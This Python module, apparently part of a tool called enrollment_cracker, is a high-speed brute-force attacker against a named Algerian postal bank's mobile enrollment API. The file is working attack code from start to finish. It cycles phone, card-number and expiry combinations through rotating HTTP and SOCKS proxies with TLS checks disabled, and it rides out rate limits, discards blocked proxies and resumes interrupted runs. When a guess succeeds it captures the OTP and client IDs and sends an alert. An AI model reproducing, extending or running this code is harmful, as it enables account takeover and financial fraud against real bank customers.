# enrollment_cracker/attacker.py
"""
High-Performance Enrollment Attacker — Fully Async with aiohttp.
Target: 10,000+ requests/second.

Architecture:
  - Hybrid Connector Model:
    - HTTP proxies: Shared TCPConnector (Zero overhead, High RPS)
    - SOCKS proxies: Per-request ProxyConnector (aiohttp_socks)
  - Async session pre-cache: INIT requests run continuously in background
  - JSESSIONID passed as Cookie header
"""
import aiohttp
import asyncio
import socket
import ssl
import time
import random
import json
import os
import urllib.parse
from typing import Optional, Dict, List

from aiohttp_socks import ProxyConnector, ProxyType

from .config import (
    TARGET_URL, MOBILE_API_URL, MOBILE_API_BASE,
    MOBILE_HEADERS, MOBILE_API_USER_AGENTS, MOBILE_API_CAPABILITIES_URL,
    CONCURRENCY, MAX_CONNECTIONS, TIMEOUT, USER_AGENTS, MAX_RETRIES,
    SESSIONS_PER_WORKER, SESSION_ROTATION_INTERVAL,
    VERBOSE
)
from .proxy_manager import ProxyManager
from .generator import PayloadGenerator, ProgressTracker, is_valid_algerian_card, is_potential_garbage_phone, is_valid_block
from .logger import (
    log_error, log_proxy_error, log_timeout,
    log_success, log_stats, error_counter, log_api_response
)
from .utils import format_phone, format_phone_mobile, format_card, generate_stamp, generate_mb_model, StaticResolver, C
from .notifier import notify_hit

# Disable SSL verification
import warnings
warnings.filterwarnings("ignore", category=ResourceWarning)
warnings.filterwarnings("ignore", category=DeprecationWarning)

SSL_CTX = ssl.create_default_context()
SSL_CTX.check_hostname = False
SSL_CTX.verify_mode = ssl.CERT_NONE
SSL_CTX.check_hostname = False
SSL_CTX.verify_mode = ssl.CERT_NONE
warnings.simplefilter("ignore", ResourceWarning) # Silence unclosed connection warnings

MOBILE_INIT_URL = "https://baridimob.poste.dz/mobilebank/service/enrollment/nextStep"
MOBILE_API_URL = "https://baridimob.poste.dz/mobilebank/service/enrollment/nextStep"

def _make_shared_connector():
    """Create a shared high-performance TCP connector for requests."""
    return aiohttp.TCPConnector(
        limit=MAX_CONNECTIONS,
        ttl_dns_cache=300,
        enable_cleanup_closed=True,
        force_close=False,
        keepalive_timeout=60,
        use_dns_cache=True
    )


class AsyncSessionPool:
    """Async pre-cache for API sessions."""

    def __init__(self, connector: aiohttp.TCPConnector, proxy_manager: ProxyManager, pool_size=50, direct_mode=False):
        self.connector = connector
        self.proxy_manager = proxy_manager
        self.pool_size = pool_size
        self.direct_mode = direct_mode
        self.refill_concurrency = 12 if direct_mode else 20 # Increased for faster session creation
        self.audit_mode = False # Default value, can be overridden if needed
        self._queue: asyncio.Queue = asyncio.Queue(maxsize=pool_size * 2)
        self._stop = asyncio.Event()
        self.service_available = asyncio.Event() # Default to available
        self.service_available.set()
        self._refill_task: Optional[asyncio.Task] = None
        self.stats = {'created': 0, 'failed': 0}
        self.session_max_age = 300 # 5 minutes

    def _ensure_connector(self):
        # We assume the passed connector is valid or we make a new one if it's None
        if self.connector is None or getattr(self.connector, 'closed', False):
             self.connector = _make_shared_connector()
        return self.connector

    async def _init_one(self, sess: aiohttp.ClientSession, sem: asyncio.Semaphore):
        """Fetch one INIT session."""
        async with sem:
            if self._stop.is_set(): return
            try:
                proxy_url = None
                if not self.direct_mode:
                    proxies = self.proxy_manager.get_proxy_sync()
                    if proxies:
                        proxy_url = list(proxies.values())[0]

                headers = MOBILE_HEADERS.copy()
                headers['User-Agent'] = random.choice(MOBILE_API_USER_AGENTS)

                if self.audit_mode or VERBOSE:
                    print(f"  {C.GRAY}[TRACE] Init session via {proxy_url or 'DIRECT'}...{C.RESET}")

                await self.service_available.wait()

                form_data = {
                    "language": "en",
                    "locale": "en",
                    "timeZone": "GMT+01:00",
                    "localeSource": "failed",
                    "stamp": generate_stamp()
                }

                # Hybrid Connector Dispatch
                if proxy_url and ('socks' in proxy_url.lower()):
                    connector = ProxyConnector.from_url(proxy_url, ssl=SSL_CTX, rdns=True)
                    try:
                        async with aiohttp.ClientSession(connector=connector, cookie_jar=aiohttp.DummyCookieJar()) as tmp_sess:
                            # Try GET first
                            async with tmp_sess.get(MOBILE_INIT_URL, headers=headers, ssl=SSL_CTX, timeout=aiohttp.ClientTimeout(total=10)) as resp:
                                if resp.status == 200:
                                    body = await resp.text()
                                    mb_val = generate_mb_model(body)
                                    if mb_val:
                                        cookies = {k: v.value for k, v in resp.cookies.items()}
                                        self._queue.put_nowait((cookies, mb_val, proxy_url, headers['User-Agent'], time.time()))
                                        self.stats['created'] += 1
                                        return
                            # Fallback POST
                            async with tmp_sess.post(MOBILE_INIT_URL, data=form_data, headers=headers, ssl=SSL_CTX, timeout=aiohttp.ClientTimeout(total=10)) as resp:
                                if resp.status == 200:
                                    body = await resp.text()
                                    mb_val = generate_mb_model(body)
                                    if mb_val:
                                        cookies = {k: v.value for k, v in resp.cookies.items()}
                                        self._queue.put_nowait((cookies, mb_val, proxy_url, headers['User-Agent'], time.time()))
                                        self.stats['created'] += 1
                    finally:
                        if not connector.closed: await connector.close()
                else:
                    # Direct or HTTP Proxy
                    try:
                        # Try GET first on the main API endpoint
                        async with sess.get(MOBILE_API_URL, headers=headers, proxy=proxy_url, ssl=SSL_CTX, timeout=aiohttp.ClientTimeout(total=5)) as resp:
                            if resp.status == 200:
                                body = await resp.text()
                                mb_val = generate_mb_model(body)
                                if mb_val:
                                    cookies = {k: v.value for k, v in resp.cookies.items()}
                                    self._queue.put_nowait((cookies, mb_val, proxy_url, headers['User-Agent'], time.time()))
                                    self.stats['created'] += 1
                                    if self.audit_mode or VERBOSE:
                                        print(f"  {C.GREEN}[TRACE] Session created (GET){C.RESET}")
                                    return
                        # Fallback POST on the main API endpoint
                        async with sess.post(MOBILE_API_URL, data=form_data, headers=headers, proxy=proxy_url, ssl=SSL_CTX, timeout=aiohttp.ClientTimeout(total=5)) as resp:
                            if resp.status == 200:
                                body = await resp.text()
                                mb_val = generate_mb_model(body)
                                if mb_val:
                                    cookies = {k: v.value for k, v in resp.cookies.items()}
                                    self._queue.put_nowait((cookies, mb_val, proxy_url, headers['User-Agent'], time.time()))
                                    self.stats['created'] += 1
                                    if self.audit_mode or VERBOSE:
                                        print(f"  {C.GREEN}[TRACE] Session created (POST){C.RESET}")
                            elif resp.status == 403 and proxy_url:
                                self.proxy_manager.remove_bad_proxy_sync(proxy_url, immediate=True)
                    except Exception as e:
                        print(f"  {C.RED}[INIT ERROR] {type(e).__name__}: {str(e)}{C.RESET}")
                        if self.audit_mode or VERBOSE:
                            print(f"  {C.RED}[TRACE] Init details: proxy={proxy_url}{C.RESET}")

            except Exception as e:
                if self.audit_mode or VERBOSE:
                    print(f"  {C.RED}[TRACE] Global Init Error: {type(e).__name__}: {str(e)}{C.RESET}")
                log_error("SessionInit", "Error", f"{type(e).__name__}: {str(e)}")
                self.stats['failed'] += 1

    async def _refill_loop(self):
        """Continuous refill loop with persistent workers."""
        if self.audit_mode: print(f"  [Pool] Refill loop started with {self.refill_concurrency} workers.")
        sem = asyncio.Semaphore(self.refill_concurrency)
        
        # Use one persistent session for ALL refills
        async with aiohttp.ClientSession(
            connector=self._ensure_connector(),
            connector_owner=False,
            cookie_jar=aiohttp.DummyCookieJar()
        ) as sess:
            async def worker(wid):
                while not self._stop.is_set():
                    try:
                        if self._queue.qsize() < self.pool_size:
                            await self._init_one(sess, sem)
                        await asyncio.sleep(0.1)
                    except:
                        await asyncio.sleep(1)
            
            # Launch stable refill workers
            refill_tasks = [worker(i) for i in range(self.refill_concurrency)]
            self._workers_task = asyncio.gather(*refill_tasks, return_exceptions=True)
            try:
                await self._workers_task
            except asyncio.CancelledError:
                pass

    async def start(self, wait: bool = True):
        # Start refill loop immediately
        # It will fill the queue in the background
        if self._refill_task is None or self._refill_task.done():
            self._refill_task = asyncio.create_task(self._refill_loop())
        
        if not wait:
            print(f"  [OK] Session pool started in background (No Wait).")
            return

        print(f"  [WAIT] Pre-warming session pool (Target: {self.pool_size} sessions)...")
        
        # Wait until we have at least 10% or timeout
        start_time = time.time()
        min_sessions = max(5, self.pool_size // 10)
        while self._queue.qsize() < min_sessions and not self._stop.is_set():
            if time.time() - start_time > 30 and self._queue.qsize() > 0:
                break
            await asyncio.sleep(0.5)
            
        print(f"  [OK] Session pool started: {self._queue.qsize()} sessions ready.")

    async def get(self) -> Optional[tuple]:
        """Get one INIT session, waiting if necessary."""
        if self._queue.empty() and not self.direct_mode:
            # First time waiting
            # Silent update (internal state only)
            # No more direct printing here to satisfy user request for silence
            pass
        
        while True:
            if self._stop.is_set():
                return None
                
            cached = None
            try:
                # Non-blocking check first
                cached = self._queue.get_nowait()
            except asyncio.QueueEmpty:
                try:
                    # Wait for a session with a timeout to stay interruptible
                    cached = await asyncio.wait_for(self._queue.get(), timeout=1.0)
                except asyncio.TimeoutError:
                    if self._stop.is_set():
                        return None
                    continue
                except Exception:
                    return None
            
            if cached:
                # Check age
                # (cookies, mb_val, proxy_url, user_agent, timestamp)
                if len(cached) == 5:
                    cookies, mb_val, proxy_url, user_agent, created_at = cached
                    if time.time() - created_at > self.session_max_age:
                        continue # Stale, get another
                    return (cookies, mb_val, proxy_url, user_agent)
                
                return cached[:4] # Compatibility

    def pool_size_current(self) -> int:
        return self._queue.qsize()

    async def stop(self):
        self._stop.set()
        if self._refill_task:
            self._refill_task.cancel()
            try:
                await self._refill_task
            except asyncio.CancelledError:
                pass
        if self.connector and not self.connector.closed:
            await self.connector.close()


class AsyncAttacker:
    """Fully async enrollment attacker with SOCKS support."""

    def __init__(self, proxy_manager: ProxyManager, direct_mode: bool = False,
                 mode: str = 'api', system_monitor=None, audit_mode: bool = False):
        self.proxy_manager = proxy_manager
        self.direct_mode = direct_mode
        self.system_monitor = system_monitor  # Fix AttributeError
        self.mode = mode
        self.found_valid_data = False
        self.found_expiry: Optional[str] = None
        self.valid_cookies: Optional[Dict] = None
        self.valid_jsessionid: Optional[str] = None
        self.stop_event = asyncio.Event()
        self.service_available = asyncio.Event()
        self.service_available.set() # Set means available
        self.current_card_total = 0 # To track total combinations for the current card
        self.audit_mode = audit_mode
        self.on_hit_callback = None
        
        # Concurrency setup
        if system_monitor:
            self.concurrency = system_monitor.get_concurrency()
        else:
            self.concurrency = CONCURRENCY
            
        # Refill Concurrency: Increased for faster attack
        self.refill_concurrency = 12 if direct_mode else min(50, self.concurrency)
        
        # Pre-cache
        self._connector: Optional[aiohttp.TCPConnector] = None
        self.session_cache: Optional[AsyncSessionPool] = None
        if mode == 'api':
            self.session_cache = AsyncSessionPool(
                self._ensure_connector(),
                proxy_manager, 
                pool_size=min(50, CONCURRENCY),
                direct_mode=direct_mode
            )
            self.session_cache.refill_concurrency = self.refill_concurrency
            self.session_cache.service_available = self.service_available
            self.session_cache.audit_mode = audit_mode


        self.stats = {
            'requests': 0, 'successes': 0, 'failures': 0,
            'proxy_errors': 0, 'timeouts': 0, 'api_errors': 0,
            'start_time': 0, 'last_log_time': 0, 'total_combinations': 0,
            'last_index': 0, 'cache_hits': 0, 'cache_misses': 0,
            '503s': 0, 'filtered': 0, 'active_checks': 0
        }
        self.stats['last_check_phone'] = "..."

    def reset_stats(self):
        """Reset attack statistics for a new run."""
        self.found_valid_data = False
        self.found_expiry = None
        self.stop_event.clear()
        self.stats.update({
            'requests': 0, 'successes': 0, 'failures': 0,
            'proxy_errors': 0, 'timeouts': 0, 'api_errors': 0,
            'total_combinations': 0, 'last_index': 0,
            'cache_hits': 0, 'cache_misses': 0,
            '503s': 0, 'filtered': 0, 'active_checks': 0
        })
        self.stats['last_check_phone'] = "..."
        self.stats['last_log_time'] = time.time()
        self.stats['start_time'] = time.time() # Ensure start_time set

    def _ensure_connector(self):
        if self._connector is None or self._connector.closed:
            self._connector = _make_shared_connector()
        return self._connector

    async def _init_api_session_inline(self, proxy_url=None):
        # ... logic similar to _init_one ...
        # (Simplified for brevity, inline logic follows same pattern or just fail/retry)
        # For robustness, just return None if complexity is high, relies on cache refill
        return (None, None)

    def _handle_response(self, text, status, phone, card, expiry):
        log_api_response(phone, card, expiry, status, text)

        res_code = "UNKNOWN"
        # Robust parsing for JSON result field
        if '"result":' in text:
            try:
                # Try JSON first for precision
                data = json.loads(text)
                res_code = str(data.get('result', 'UNKNOWN'))
            except:
                # Fallback to string split
                raw_res = text.split('"result":')[1].split(',')[0].split('}')[0].strip()
                res_code = raw_res
            
        if res_code == "123": res_code = "INVALID_DATA"
        elif res_code == "0": res_code = "SUCCESS"
        elif res_code == "1": res_code = "FAILED" # Expected for invalid expiry

        color = C.GRAY
        if status != 200: color = C.RED
        elif res_code == "SUCCESS": 
            color = C.GREEN
            # CRITICAL: Always print success to stdout even if silent
            print(f"\n{C.GREEN}[HIT] {phone} | {card} | {expiry}{C.RESET}\n", flush=True)
        elif res_code == "INVALID_DATA": color = C.DIM
        
        if self.audit_mode or VERBOSE:
            # Audit mode or explicit verbose enables per-request printing
            print(f"{color}[{status}] {phone} | {card} | {expiry} -> {res_code}{C.RESET}")
        
        if '"result":123' in text:
            return
        elif 'otp' in text.lower() or '"result":0' in text:
            # We don't increment requests here again, it was done in handle call or before
            elapsed = time.time() - self.stats['start_time']
            print(f"\n{C.GREEN}[!!!] VALID ENROLLMENT FOUND: {phone}|{card}|{expiry}{C.RESET}")
            self.found_valid_data = True
            self.found_expiry = expiry
            self.stop_event.set()
            log_success(phone, card, expiry, text)
            
            # Extract minimal info for notification to avoid JSON clutter
            notif_info = "Success"
            try:
                data = json.loads(text)
                otp_id = data.get('step', {}).get('inputs', [{}])[0].get('value', 'N/A')
                client_id = data.get('step', {}).get('inputs', [{}])[2].get('value', 'N/A')
                notif_info = f"ID: {otp_id} | Client: {client_id}"
            except:
                pass

            notify_hit(phone, card, expiry, self.current_card_total, elapsed, notif_info)
            
            if self.on_hit_callback:
                self.on_hit_callback(phone, card, expiry)

    async def _check_enrollment_api(self, sess: aiohttp.ClientSession,
                                     phone: str, card: str, expiry: str):
        # --- LOCAL FILTERING (Card Level) ---
        if not is_valid_algerian_card(card):
            self.stats['filtered'] += 1
            return

        self.stats['last_check_phone'] = phone # Track for status bar
        self.stats['active_checks'] = self.stats.get('active_checks', 0) + 1 # Increment in-flight
        
        try:
            if self.stop_event.is_set():
                return

            # Definitive Retry Loop: No possibility missed
            # Correct Wait Loop: Never skip a card
            while not self.stop_event.is_set():
                proxy_url = None
                cached = None
                try:
                    # Wait for a session indefinitely (with internal timeout for cancellation check)
                    cached = await self.session_cache.get() if self.session_cache else None
                    if not cached:
                        if self.direct_mode:
                            # In direct mode, we can try to init ourselves if pool is empty
                            # but better to let the pool fill up. 
                            await asyncio.sleep(0.5)
                            continue
                        else:
                            await asyncio.sleep(0.5)
                            continue
                            
                    cookies, server_mb_model, proxy_url, user_agent = cached
                    
                    if not proxy_url and not self.direct_mode:
                        # If not in direct mode and no proxy, this session is unusable.
                        # Put it back and try to get another.
                        if self.session_cache:
                            self.session_cache._queue.put_nowait(cached)
                        await asyncio.sleep(0.1) # Avoid tight loop
                        continue 

                    # Pre-constructed Headers
                    headers = {
                        'Accept': 'application/json, application/*+json',
                        'Content-Type': 'application/x-www-form-urlencoded',
                        'Platform': 'android',
                        'Spec-Revision': '29200428', # Restored v2.0 working revision
                        'User-Agent': user_agent,
                        'Accept-Language': 'en', # Matched with successful logs
                        'Connection': 'Keep-Alive',
                        'Accept-Encoding': 'gzip', # Matched with successful logs
                    }

                    # Correct 10-digit phone with space for Algerian Mobile API
                    phone_fmt = f"{phone[:4]} {phone[4:]}"
                    mb_model_encoded = urllib.parse.quote(server_mb_model, safe='')
                    form_data = f"language=en&locale=en&timeZone=GMT%2B02%3A00&param.ext_phone={urllib.parse.quote(phone_fmt)}&param.ext_cardNumber={card}&param.mb_model={mb_model_encoded}&param.ext_cardExpiryDate={expiry.replace('/', '%2F')}&localeSource=failed&stamp={generate_stamp()}"
                    
                    async with sess.post(
                        MOBILE_API_URL, 
                        data=form_data, 
                        headers=headers, 
                        cookies=cookies, 
                        proxy=proxy_url, 
                        ssl=SSL_CTX, 
                        timeout=aiohttp.ClientTimeout(total=TIMEOUT)
                    ) as resp:
                        status = resp.status
                        text = await resp.text()
                        
                        # PERSISTENT COOKIES: Update the session state
                        if resp.cookies:
                            for k, v in resp.cookies.items():
                                cookies[k] = v.value
                        
                        self._handle_response(text, status, phone, card, expiry)
                        
                        self.stats['requests'] += 1
                        if status == 200:
                            # Put the session back for reuse
                            if self.session_cache:
                                self.session_cache._queue.put_nowait(cached)
                            return # Success - move to next expiry
                        
                        if status == 503 or status == 429:
                            self.stats['503s'] += 1
                            if self.service_available.is_set():
                                self.service_available.clear()
                                await asyncio.sleep(1) # Faster recovery from rate limit
                                self.service_available.set()
                            else:
                                await self.service_available.wait()
                            
                            if self.session_cache:
                                self.session_cache._queue.put_nowait(cached)
                            continue # Retry THIS expiry with a new or same session
                        
                        # For 403 or other errors, rotation might be needed
                        self.stats['failures'] += 1
                        if self.session_cache:
                            self.session_cache._queue.put_nowait(cached)
                        
                        await asyncio.sleep(0.2) # Minimal backoff
                        continue # RETRY: Never skip an expiry unless success or explicit stop

                except (aiohttp.ClientError, asyncio.TimeoutError, OSError) as e:
                    # Log error, put session back, and retry this card with a new session
                    log_error("API_Request", "NetworkError", f"{type(e).__name__}: {str(e)}")
                    self.stats['failures'] += 1 # Count as a failure for this attempt
                    if self.session_cache and cached:
                        self.session_cache._queue.put_nowait(cached) # Put back the session
                    await asyncio.sleep(0.1) # Minimal wait before retry
                    continue # Retry the while loop to get a new session for this card
                except Exception as e:
                    log_error("API_Request", "UnhandledError", f"{type(e).__name__}: {str(e)}")
                    self.stats['failures'] += 1
                    if self.session_cache and cached:
                        self.session_cache._queue.put_nowait(cached)
                    break # Break out of the while loop, this card is done
        finally:
            self.stats['active_checks'] -= 1

    def _print_stats(self):
        # ... existing stats logic ...
        elapsed = time.time() - self.stats['start_time']
        if elapsed > 0:
            rps = self.stats['requests'] / elapsed
            s503 = self.stats.get('503s', 0)
            cache_rate = 0
            total_cache_attempts = self.stats['cache_hits'] + self.stats['failures']
            if total_cache_attempts > 0:
                cache_rate = (self.stats['cache_hits'] / total_cache_attempts) * 100
                
            working_proxies = len(self.proxy_manager.working_proxies) if self.proxy_manager else 0
            
            filtered = self.stats.get('filtered', 0)
            failures = self.stats.get('failures', 0)
            total_checked = self.stats['requests'] + failures + filtered
            tps = total_checked / elapsed # Total Processed per second
            
            # ETA Calculation
            eta_str = "N/A"
            if total_checked > 0 and self.current_card_total > total_checked:
                remaining = self.current_card_total - total_checked
                eta_secs = remaining / tps if tps > 0 else 0
                if eta_secs > 3600:
                    eta_str = f"{eta_secs/3600:.1f}h"
                elif eta_secs > 60:
                    eta_str = f"{eta_secs/60:.1f}m"
                else:
                    eta_str = f"{eta_secs:.0f}s"

            pool_size = self.session_cache.pool_size_current() if self.session_cache else 0
            
            # Active (In-flight) requests
            active_reqs = self.stats.get('active_checks', 0)
            
            # Use self.stats to track last check
            last_checked = self.stats.get('last_check_phone', '...')
            
            print(f"\rSEARCH: {total_checked:,.0f} ({tps:,.1f}/s) | OK: {C.GREEN}{self.stats['requests']}{C.RESET} | FAIL: {C.RED}{failures}{C.RESET} | ACTIVE: {C.CYAN}{active_reqs}{C.RESET} | ETA: {C.CYAN}{eta_str}{C.RESET} | Pool: {pool_size} | Last: {last_checked}", end="", flush=True)

            # Persist stats every 5 seconds
            if time.time() - self.stats['last_log_time'] > 5:
                # Check for High Pressure
                pressure_msg = ""
                if self.system_monitor:
                    info = self.system_monitor.get_system_info()
                    # We can't easily see pressure here without modifying get_system_info, 
                    # but we can see the resulting concurrency.
                    if self.concurrency > self.system_monitor.get_concurrency() * 1.5:
                         pressure_msg = f" {C.YELLOW}[BOTTLENECK]{C.RESET}"

                log_stats(self.stats['requests'], rps, self.stats['proxy_errors'], elapsed, cache_rate)
                self.stats['last_log_time'] = time.time()
                if pressure_msg:
                    print(pressure_msg, end="")

    async def start_discovery(self, phone_mask: str, card: str, expiry_mask: str, start_index: int = 0, 
                             checkpoint_callback=None, on_hit_callback=None):
        self.on_hit_callback = on_hit_callback
        # ... logic ...
        # (Updated to ensure cleanup and session reuse)
        card_prefix = card[:8] if len(card) >= 8 else ""
        try:
            self.current_card_total = PayloadGenerator.count_combinations(phone_mask, expiry_mask, card_prefix=card_prefix)
        except Exception:
            self.current_card_total = 0
            
        if self.session_cache:
            if self.session_cache._refill_task is None or self.session_cache._refill_task.done():
                print(f"  {C.CYAN}⚡  Initializing session pool ({self.refill_concurrency} workers)...{C.RESET}", flush=True)
                await self.session_cache.start(wait=False)

        # Re-implement local resume logic
        progress_file = f"logs/progress_{card}.json"
        if start_index == 0 and os.path.exists(progress_file):
            try:
                with open(progress_file, "r") as f:
                    data = json.load(f)
                    start_index = data.get("index", 0)
                    if start_index >= self.current_card_total:
                        start_index = 0
                    else:
                        print(f"  {C.YELLOW}♻️   Resuming from index {start_index:,}...{C.RESET}")
            except: pass

        self.stop_event.clear()
        self.found_valid_data = False
        self.found_expiry = None
        self.reset_stats()
        self.stats['start_time'] = time.time()
        
        sem = asyncio.Semaphore(self.concurrency)
        
        async def stats_printer():
            while not self.stop_event.is_set():
                await asyncio.sleep(1)
                # Update concurrency from monitor if available
                if self.system_monitor:
                    self.concurrency = self.system_monitor.get_concurrency()
                self._print_stats()
        stats_task = asyncio.create_task(stats_printer())

        # Shared high-speed session for the attack
        main_connector = self._ensure_connector()
        async with aiohttp.ClientSession(
            connector=main_connector,
            connector_owner=False,
            cookie_jar=aiohttp.DummyCookieJar()
        ) as sess:
            # Fixed worker pool (Respecting config.CONCURRENCY cap)
            active_concurrency = min(self.concurrency, 500) # Increased cap for higher speed
            queue = asyncio.Queue(maxsize=active_concurrency * 2)
            
            async def worker(wid):
                while not self.stop_event.is_set():
                    try:
                        try:
                            item = await asyncio.wait_for(queue.get(), timeout=1.0)
                        except asyncio.TimeoutError:
                            continue
                        
                        p, c, e = item
                        await self._check_enrollment_api(sess, p, c, e)
                        queue.task_done()
                    except asyncio.CancelledError:
                        break
                    except Exception as e:
                        if not self.stop_event.is_set():
                            log_error(f"Worker-{wid}", "Task Error", str(e))
                        try: queue.task_done()
                        except: pass

            # Start workers
            worker_tasks = [asyncio.create_task(worker(i)) for i in range(active_concurrency)]
            print(f"  🚀  Attack started! Feeding {self.current_card_total:,} combinations...", flush=True)
            
            # Feed combinations
            for idx, phone, expiry in PayloadGenerator.generate_all_combinations(
                 phone_mask, expiry_mask, card_prefix=card_prefix
            ):
                if idx < start_index:
                    continue

                if self.stop_event.is_set() or self.found_valid_data:
                    break
                
                await queue.put((phone, card, expiry))
                
                if idx % 200 == 0:
                    with open(progress_file, "w") as f:
                        json.dump({"index": idx, "time": time.time(), "phone": phone, "expiry": expiry}, f)
                    if checkpoint_callback: checkpoint_callback(idx)
                
                if idx % 50000 == 0:
                    if checkpoint_callback:
                        checkpoint_callback(idx)

            # Wait for completion
            if not self.stop_event.is_set():
                 # Use a simple join with timeout to avoid hanging if things go south
                 try:
                     await asyncio.wait_for(queue.join(), timeout=30)
                 except asyncio.TimeoutError:
                     pass

            for w in worker_tasks:
                w.cancel()
            await asyncio.gather(*worker_tasks, return_exceptions=True)
            
        stats_task.cancel()
        try: await stats_task
        except asyncio.CancelledError: pass
        
        # Append results
        with open("logs/results.txt", "a", encoding='utf-8') as f:
            status = "SUCCESS" if self.found_valid_data else "FAIL"
            expiry_info = f" | Expiry: {self.found_expiry}" if self.found_expiry else ""
            f.write(f"\n{card} | {phone_mask} | {status} | Req: {self.stats['requests']} | RPS: {(self.stats['requests']/max(1, time.time()-self.stats['start_time'])):.1f}{expiry_info}\n")

    async def cleanup(self):
        self.stop_event.set()
        if self.session_cache:
            await self.session_cache.stop()
        if self._connector:
            await self._connector.close()
